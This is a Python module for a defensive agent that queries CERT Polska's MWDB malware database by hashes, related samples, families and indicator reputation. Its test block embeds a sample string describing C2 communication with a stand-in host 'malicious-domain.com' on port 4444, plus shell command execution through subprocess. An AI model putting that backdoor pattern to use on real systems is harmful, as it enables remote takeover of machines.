"""
MWDB Integration Agent - Malware Database Analysis

Integrates with CERT Polska's MWDB (Malware Database) core system:
https://github.com/CERT-Polska/mwdb-core

Features:
- Submit code/files for malware analysis
- Query malware database for similar samples
- Get analysis results and IOCs
- Check reputation of code patterns
- Retrieve malware family information
"""

import aiohttp
import hashlib
import json
import sys
from typing import Dict, List, Any, Optional
from dataclasses import dataclass
from datetime import datetime

# Fix Windows console encoding
if sys.platform == "win32":
    sys.stdout.reconfigure(encoding='utf-8')


@dataclass
class MWDBAnalysisResult:
    """Result from MWDB analysis"""
    sha256: str
    md5: str
    file_name: str
    file_size: int
    upload_time: str
    status: str  # 'pending', 'analyzed', 'malicious', 'benign'
    malware_family: Optional[str]
    tags: List[str]
    attributes: Dict[str, Any]
    confidence: float
    iocs: List[Dict[str, str]]  # Indicators of Compromise
    relations: List[str]  # Related samples
    analysis_url: str


@dataclass
class MWDBSearchResult:
    """Search result from MWDB"""
    sha256: str
    file_name: str
    file_type: str
    upload_time: str
    malware_family: Optional[str]
    tags: List[str]
    similarity_score: float


class MWDBIntegrationAgent:
    """Agent for integrating with MWDB malware database"""
    
    def __init__(self, config: Dict[str, Any]):
        self.config = config
        
        # MWDB configuration
        mwdb_config = config.get('mwdb', {})
        self.mwdb_url = mwdb_config.get('url', 'https://mwdb.cert.pl')
        self.api_key = mwdb_config.get('api_key', '')
        self.enabled = mwdb_config.get('enabled', False)
        
        # Headers for API requests
        self.headers = {
            'Authorization': f'Bearer {self.api_key}' if self.api_key else '',
            'Content-Type': 'application/json'
        }
        
        # Analysis options
        self.auto_submit = mwdb_config.get('auto_submit', False)
        self.min_confidence = mwdb_config.get('min_confidence', 0.7)
    
    async def submit_code(
        self, 
        code: str,
        file_name: str = 'unknown.py',
        metadata: Dict[str, Any] = None
    ) -> MWDBAnalysisResult:
        """
        Submit code to MWDB for analysis
        
        Args:
            code: Source code to analyze
            file_name: Name of the file
            metadata: Additional metadata
            
        Returns:
            MWDBAnalysisResult with analysis details
        """
        if not self.enabled:
            return self._create_disabled_result(code, file_name)
        
        print(f"📤 Submitting {file_name} to MWDB...")
        
        try:
            # Calculate hashes
            code_bytes = code.encode('utf-8')
            sha256 = hashlib.sha256(code_bytes).hexdigest()
            md5 = hashlib.md5(code_bytes).hexdigest()
            
            # Check if already analyzed
            existing = await self._check_existing(sha256)
            if existing:
                print(f"  ✓ Sample already analyzed (SHA256: {sha256[:16]}...)")
                return existing
            
            # Submit new sample
            async with aiohttp.ClientSession() as session:
                # Prepare upload data
                upload_data = {
                    'file': {
                        'name': file_name,
                        'content': code,
                        'sha256': sha256,
                        'md5': md5
                    },
                    'metadata': metadata or {}
                }
                
                async with session.post(
                    f'{self.mwdb_url}/api/file',
                    headers=self.headers,
                    json=upload_data,
                    timeout=aiohttp.ClientTimeout(total=30)
                ) as response:
                    
                    if response.status == 200:
                        result = await response.json()
                        print(f"  ✓ Submitted successfully (ID: {result.get('id', 'unknown')})")
                        return await self._parse_analysis_result(result, sha256, md5, file_name, code_bytes)
                    else:
                        error_text = await response.text()
                        print(f"  ✗ Submission failed: {response.status} - {error_text}")
                        return self._create_error_result(sha256, md5, file_name, code_bytes, f"HTTP {response.status}")
        
        except Exception as e:
            print(f"  ✗ Error submitting to MWDB: {e}")
            return self._create_error_result('', '', file_name, b'', str(e))
    
    async def _check_existing(self, sha256: str) -> Optional[MWDBAnalysisResult]:
        """Check if sample already exists in MWDB"""
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(
                    f'{self.mwdb_url}/api/file/{sha256}',
                    headers=self.headers,
                    timeout=aiohttp.ClientTimeout(total=10)
                ) as response:
                    
                    if response.status == 200:
                        result = await response.json()
                        return await self._parse_analysis_result(
                            result, 
                            sha256, 
                            result.get('md5', ''),
                            result.get('file_name', 'unknown'),
                            b''
                        )
                    else:
                        return None
        except:
            return None
    
    async def search_similar(
        self,
        code: str,
        threshold: float = 0.8
    ) -> List[MWDBSearchResult]:
        """
        Search for similar samples in MWDB
        
        Args:
            code: Source code to search for
            threshold: Similarity threshold (0.0-1.0)
            
        Returns:
            List of similar samples
        """
        if not self.enabled:
            return []
        
        try:
            sha256 = hashlib.sha256(code.encode('utf-8')).hexdigest()
            
            async with aiohttp.ClientSession() as session:
                # Search by hash
                async with session.get(
                    f'{self.mwdb_url}/api/file/{sha256}/related',
                    headers=self.headers,
                    timeout=aiohttp.ClientTimeout(total=15)
                ) as response:
                    
                    if response.status == 200:
                        data = await response.json()
                        results = []
                        
                        for item in data.get('files', []):
                            result = MWDBSearchResult(
                                sha256=item.get('sha256', ''),
                                file_name=item.get('file_name', 'unknown'),
                                file_type=item.get('file_type', 'unknown'),
                                upload_time=item.get('upload_time', ''),
                                malware_family=item.get('family', None),
                                tags=item.get('tags', []),
                                similarity_score=item.get('similarity', 0.0)
                            )
                            
                            if result.similarity_score >= threshold:
                                results.append(result)
                        
                        return results
                    else:
                        return []
        
        except Exception as e:
            print(f"Error searching MWDB: {e}")
            return []
    
    async def get_malware_families(self) -> List[Dict[str, Any]]:
        """Get list of known malware families from MWDB"""
        if not self.enabled:
            return []
        
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(
                    f'{self.mwdb_url}/api/families',
                    headers=self.headers,
                    timeout=aiohttp.ClientTimeout(total=10)
                ) as response:
                    
                    if response.status == 200:
                        data = await response.json()
                        return data.get('families', [])
                    else:
                        return []
        except:
            return []
    
    async def check_iocs(self, code: str) -> List[Dict[str, str]]:
        """
        Check code for known Indicators of Compromise
        
        Args:
            code: Source code to check
            
        Returns:
            List of IOCs found in the code
        """
        if not self.enabled:
            return []
        
        iocs = []
        
        # Extract potential IOCs from code
        import re
        
        # IP addresses
        ip_pattern = r'\b(?:\d{1,3}\.){3}\d{1,3}\b'
        for match in re.finditer(ip_pattern, code):
            ip = match.group(0)
            if await self._check_ioc_reputation(ip, 'ip'):
                iocs.append({'type': 'ip', 'value': ip, 'severity': 'HIGH'})
        
        # URLs
        url_pattern = r'https?://[^\s<>"{}|\\^`\[\]]+'
        for match in re.finditer(url_pattern, code):
            url = match.group(0)
            if await self._check_ioc_reputation(url, 'url'):
                iocs.append({'type': 'url', 'value': url, 'severity': 'HIGH'})
        
        # Email addresses
        email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
        for match in re.finditer(email_pattern, code):
            email = match.group(0)
            if await self._check_ioc_reputation(email, 'email'):
                iocs.append({'type': 'email', 'value': email, 'severity': 'MEDIUM'})
        
        # Domain names
        domain_pattern = r'\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,}\b'
        for match in re.finditer(domain_pattern, code):
            domain = match.group(0)
            if await self._check_ioc_reputation(domain, 'domain'):
                iocs.append({'type': 'domain', 'value': domain, 'severity': 'MEDIUM'})
        
        return iocs
    
    async def _check_ioc_reputation(self, ioc: str, ioc_type: str) -> bool:
        """Check if IOC is known malicious"""
        if not self.enabled:
            return False
        
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(
                    f'{self.mwdb_url}/api/ioc/{ioc_type}/{ioc}',
                    headers=self.headers,
                    timeout=aiohttp.ClientTimeout(total=5)
                ) as response:
                    
                    if response.status == 200:
                        data = await response.json()
                        return data.get('malicious', False)
                    else:
                        return False
        except:
            return False
    
    async def _parse_analysis_result(
        self,
        data: Dict[str, Any],
        sha256: str,
        md5: str,
        file_name: str,
        content: bytes
    ) -> MWDBAnalysisResult:
        """Parse MWDB API response into analysis result"""
        
        # Extract tags
        tags = data.get('tags', [])
        if isinstance(tags, list):
            tags = [t.get('tag', t) if isinstance(t, dict) else str(t) for t in tags]
        
        # Extract attributes
        attributes = data.get('attributes', {})
        
        # Determine status
        status = 'analyzed'
        if any(tag in ['malware', 'malicious', 'trojan', 'virus'] for tag in tags):
            status = 'malicious'
        elif 'benign' in tags or 'clean' in tags:
            status = 'benign'
        
        # Calculate confidence
        confidence = data.get('confidence', 0.5)
        if 'analysis' in data and 'confidence' in data['analysis']:
            confidence = data['analysis']['confidence']
        
        # Extract IOCs
        iocs = []
        if 'iocs' in data:
            iocs = data['iocs']
        
        # Get relations
        relations = data.get('relations', [])
        if isinstance(relations, list):
            relations = [r.get('sha256', '') for r in relations if isinstance(r, dict)]
        
        return MWDBAnalysisResult(
            sha256=sha256,
            md5=md5,
            file_name=file_name,
            file_size=len(content),
            upload_time=data.get('upload_time', datetime.now().isoformat()),
            status=status,
            malware_family=data.get('family', None),
            tags=tags,
            attributes=attributes,
            confidence=confidence,
            iocs=iocs,
            relations=relations,
            analysis_url=f"{self.mwdb_url}/file/{sha256}"
        )
    
    def _create_disabled_result(self, code: str, file_name: str) -> MWDBAnalysisResult:
        """Create result when MWDB is disabled"""
        code_bytes = code.encode('utf-8')
        sha256 = hashlib.sha256(code_bytes).hexdigest()
        md5 = hashlib.md5(code_bytes).hexdigest()
        
        return MWDBAnalysisResult(
            sha256=sha256,
            md5=md5,
            file_name=file_name,
            file_size=len(code_bytes),
            upload_time=datetime.now().isoformat(),
            status='not_analyzed',
            malware_family=None,
            tags=['mwdb_disabled'],
            attributes={},
            confidence=0.0,
            iocs=[],
            relations=[],
            analysis_url=''
        )
    
    def _create_error_result(
        self,
        sha256: str,
        md5: str,
        file_name: str,
        content: bytes,
        error: str
    ) -> MWDBAnalysisResult:
        """Create error result"""
        return MWDBAnalysisResult(
            sha256=sha256 or hashlib.sha256(content).hexdigest(),
            md5=md5 or hashlib.md5(content).hexdigest(),
            file_name=file_name,
            file_size=len(content),
            upload_time=datetime.now().isoformat(),
            status='error',
            malware_family=None,
            tags=['error'],
            attributes={'error': error},
            confidence=0.0,
            iocs=[],
            relations=[],
            analysis_url=''
        )


if __name__ == "__main__":
    import asyncio
    import yaml
    import os
    from dotenv import load_dotenv
    
    load_dotenv()
    
    config = {
        'mwdb': {
            'url': os.getenv('MWDB_URL', 'https://mwdb.cert.pl'),
            'api_key': os.getenv('MWDB_API_KEY', ''),
            'enabled': False,  # Set to True when configured
            'auto_submit': False,
            'min_confidence': 0.7
        }
    }
    
    agent = MWDBIntegrationAgent(config)
    
    # Test code with suspicious patterns
    test_code = """
import socket
import subprocess

# Suspicious C2 communication
c2_server = "malicious-domain.com"
c2_port = 4444

def connect_c2():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((c2_server, c2_port))
    return sock

def execute_command(cmd):
    result = subprocess.run(cmd, shell=True, capture_output=True)
    return result.stdout
"""
    
    print("🧪 Testing MWDB Integration Agent\n")
    
    async def test():
        # Submit code
        result = await agent.submit_code(test_code, 'suspicious.py')
        
        print(f"\n📊 Analysis Result:")
        print(f"  SHA256: {result.sha256}")
        print(f"  Status: {result.status}")
        print(f"  Confidence: {result.confidence:.2f}")
        print(f"  Tags: {', '.join(result.tags)}")
        
        if result.malware_family:
            print(f"  Malware Family: {result.malware_family}")
        
        # Check for IOCs
        iocs = await agent.check_iocs(test_code)
        if iocs:
            print(f"\n  ⚠️  IOCs Found:")
            for ioc in iocs:
                print(f"    - {ioc['type'].upper()}: {ioc['value']} ({ioc['severity']})")
    
    asyncio.run(test())
